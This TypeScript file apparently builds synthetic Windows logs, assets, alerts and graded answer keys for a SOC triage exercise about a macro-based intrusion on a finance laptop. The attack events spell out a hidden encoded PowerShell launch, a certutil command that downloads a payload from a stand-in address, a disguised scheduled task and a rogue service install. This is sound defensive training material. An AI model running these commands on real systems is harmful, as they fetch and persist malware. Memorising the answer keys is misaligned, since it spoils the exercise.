import { clock } from "../query";
import type { LogEvent, LogSource, Proc, SocAlert } from "../types";

/** Northwind Freight Ltd. Every address is private (RFC 1918) or reserved for documentation (RFC 5737). */
export const HOST = "FIN-LT-07";
export const HOST_IP = "10.20.60.7";
export const SECOND_HOST = "FIN-LT-11";
export const SECOND_IP = "10.20.60.21";
export const FILE_SERVER = "FS02";
export const DC = "DC01";
export const CA_HOST = "CA01";
export const C2_IP = "203.0.113.45";
export const SERVICE_NAME = "WinUpdSvc";
export const TICKETS = 3;
export const DAY = "Dec 18";
/** The PowerShell process that Word started. */
export const PS_PID = 5208;

export const ALERT_ID = "EDR-9120";
export const ADMIN_ALERT_ID = "EDR-9102";

let nextId = 1;

function ev(source: LogSource, ts: number, host: string, fields: Record<string, string>, raw: string): LogEvent {
  return { id: nextId++, ts, source, host, fields, raw: `${DAY} ${clock(ts)} ${host} ${raw}` };
}

function proc(ts: number, host: string, user: string, parent: string, image: string, command: string): LogEvent {
  return ev("windows_security", ts, host, { event_id: "4688", user, src_ip: "", logon_type: "", process: image, parent }, `Security 4688 New process: ${image}. Parent: ${parent}. Account: ${user}. Command line: ${command}`);
}

function logon(ts: number, host: string, user: string, type: number, from: string) {
  return ev("windows_security", ts, host, { event_id: "4624", user, src_ip: from, logon_type: String(type), process: "" }, `Security 4624 Logon type ${type}. Account: ${user}. Source address: ${from}`);
}

function ticket(ts: number, user: string, service: string, encryption: string) {
  return ev("windows_security", ts, DC, { event_id: "4769", user, src_ip: "", logon_type: "", process: "", service, encryption }, `Security 4769 Service ticket requested. Account: ${user}. Service: ${service}. Ticket encryption type: ${encryption}`);
}

const h = (hours: number, minutes = 0, seconds = 0) => hours * 3600 + minutes * 60 + seconds;

function build(): LogEvent[] {
  nextId = 1;
  const events: LogEvent[] = [];
  // Ordinary day: finance staff open documents, file shares are used, and Kerberos tickets use AES.
  const staff: [string, string, string][] = [
    ["10.20.60.12", "FIN-PC-03", "mia.chen"],
    ["10.20.60.31", "FIN-LT-04", "j.park"],
    ["10.20.60.40", "FIN-LT-09", "r.silva"],
    [SECOND_IP, SECOND_HOST, "t.adeyemi"],
  ];
  for (let i = 0; i < 24; i++) {
    const [ip, host, user] = staff[i % staff.length];
    events.push(proc(h(8, 2) + i * 700, host, user, "explorer.exe", i % 3 === 0 ? "EXCEL.EXE" : "chrome.exe", i % 3 === 0 ? `EXCEL.EXE "C:\\Finance\\ledger-${i}.xlsx"` : "chrome.exe --profile-directory=Default"));
    events.push(logon(h(8, 3) + i * 700, FILE_SERVER, user, 3, ip));
    events.push(ticket(h(8, 3) + i * 700, user, ["cifs/fs02", "http/intranet", "ldap/dc01"][i % 3], "0x12"));
  }
  // An administrator opens a remote desktop session from the jump host, the normal way type 10 logons happen here.
  events.push(logon(h(8, 20), "FIN-LT-04", "adm.kowalski", 10, "10.20.30.250"));
  events.push(logon(h(9, 5), FILE_SERVER, "adm.kowalski", 10, "10.20.30.250"));
  // A software update service is installed on another laptop by the endpoint team, with a change record.
  events.push(ev("windows_security", h(8, 45), "FIN-LT-09", { event_id: "7045", user: "SYSTEM", src_ip: "", logon_type: "", process: "", service: "NorthwindUpdateAgent" }, 'System 7045 New service installed: "NorthwindUpdateAgent", started as LocalSystem (change CHG-1204)'));
  // Certificate admin checks the store on the certificate server, as every month.
  events.push(proc(h(9, 30), CA_HOST, "svc.certadmin", "mmc.exe", "certutil.exe", "certutil.exe -store My"));
  events.push(proc(h(9, 31), CA_HOST, "svc.certadmin", "mmc.exe", "certutil.exe", "certutil.exe -viewstore My"));

  // The attack on FIN-LT-07.
  const u = "m.lopez";
  events.push(proc(h(9, 40, 55), HOST, u, "explorer.exe", "WINWORD.EXE", 'WINWORD.EXE "C:\\Users\\m.lopez\\Downloads\\invoice-1187.docm"'));
  events.push(proc(h(9, 41, 2), HOST, u, "WINWORD.EXE", "powershell.exe", "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0A... (about 1,800 characters)"));
  events.push(proc(h(9, 41, 9), HOST, u, "powershell.exe", "certutil.exe", "certutil.exe -urlcache -f http://203.0.113.45/u.bin C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe"));
  events.push(proc(h(9, 41, 14), HOST, u, "powershell.exe", "u.exe", "C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe"));
  events.push(proc(h(9, 43, 30), HOST, u, "u.exe", "schtasks.exe", 'schtasks.exe /create /tn "OneDrive Sync Check" /tr C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe /sc onlogon'));
  events.push(ev("windows_security", h(9, 43, 31), HOST, { event_id: "4698", user: u, src_ip: "", logon_type: "", process: "schtasks.exe", task: "OneDrive Sync Check" }, `Security 4698 Scheduled task created: "OneDrive Sync Check". Runs: C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe at logon. Account: ${u}`));
  events.push(ticket(h(9, 52, 10), u, "svc-sql", "0x17"));
  events.push(ticket(h(9, 52, 11), u, "svc-backup", "0x17"));
  events.push(ticket(h(9, 52, 12), u, "svc-print", "0x17"));
  events.push(logon(h(10, 5, 44), FILE_SERVER, u, 3, HOST_IP));
  events.push(logon(h(10, 8, 2), SECOND_HOST, u, 10, HOST_IP));
  events.push(ev("windows_security", h(10, 8, 20), SECOND_HOST, { event_id: "7045", user: "SYSTEM", src_ip: "", logon_type: "", process: "", service: SERVICE_NAME }, `System 7045 New service installed: "${SERVICE_NAME}", started as LocalSystem. Image: C:\\Windows\\Temp\\wu.exe`));
  events.sort((a, b) => a.ts - b.ts || a.id - b.id);
  return events.map((event, index) => ({ ...event, id: index + 1 }));
}

export const MACRO_EVENTS = build();

export const MACRO_ASSETS = [
  { ip: HOST_IP, name: HOST, note: "Finance laptop used by m.lopez. Command-line capture is on. She says she opened an invoice attachment from an email." },
  { ip: SECOND_IP, name: SECOND_HOST, note: "Finance laptop used by t.adeyemi. Normal logons here come from the owner at the keyboard." },
  { ip: "10.20.30.42", name: FILE_SERVER, note: "Finance file server. Many staff sign in here with type 3 logons to reach shares, every day." },
  { ip: "10.20.30.5", name: DC, note: "Domain controller. Records Kerberos service ticket requests (4769)." },
  { ip: "10.20.30.250", name: "Jump host", note: "Where administrators start remote desktop sessions. Type 10 logons from this address are normal." },
  { ip: "10.20.30.60", name: CA_HOST, note: "Certificate server. The certificate administrator runs certutil here from the console, monthly." },
];

export const MACRO_ALERTS: SocAlert[] = [
  {
    id: ALERT_ID,
    title: "Office application spawned a script interpreter",
    severity: "high",
    time: "09:41",
    pivot: `host=${HOST} event_id=4688`,
    detail: [`Host: ${HOST}   User: m.lopez   Technique: T1059.001 PowerShell`, "Process: powershell.exe   Parent: WINWORD.EXE (invoice-1187.docm)", "The user opened an invoice attachment from an email."],
    answer: "escalate",
  },
  {
    id: ADMIN_ALERT_ID,
    title: "certutil.exe run with store arguments",
    severity: "medium",
    time: "09:30",
    pivot: `host=${CA_HOST} process=certutil.exe`,
    detail: [`Host: ${CA_HOST}   User: svc.certadmin   Technique: T1218 signed binary proxy execution`, "Process: certutil.exe -store My   Parent: mmc.exe", "The certificate administrator checks the store here every month. No download, no outside address."],
    answer: "false-positive",
  },
];

export const MACRO_PROCESSES: Proc[] = [
  { pid: 4, ppid: 0, user: "SYSTEM", cmd: "System", started: "08:02" },
  { pid: 612, ppid: 4, user: "m.lopez", cmd: "explorer.exe", started: "08:15" },
  { pid: 5100, ppid: 612, user: "m.lopez", cmd: 'WINWORD.EXE "C:\\Users\\m.lopez\\Downloads\\invoice-1187.docm"', started: "09:40" },
  { pid: PS_PID, ppid: 5100, user: "m.lopez", cmd: "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0A...", started: "09:41" },
  { pid: 5230, ppid: PS_PID, user: "m.lopez", cmd: "certutil.exe -urlcache -f http://203.0.113.45/u.bin C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe", started: "09:41" },
  { pid: 5260, ppid: PS_PID, user: "m.lopez", cmd: "C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe", started: "09:41" },
  { pid: 5420, ppid: 5260, user: "m.lopez", cmd: 'schtasks.exe /create /tn "OneDrive Sync Check" /tr C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe /sc onlogon', started: "09:43" },
];
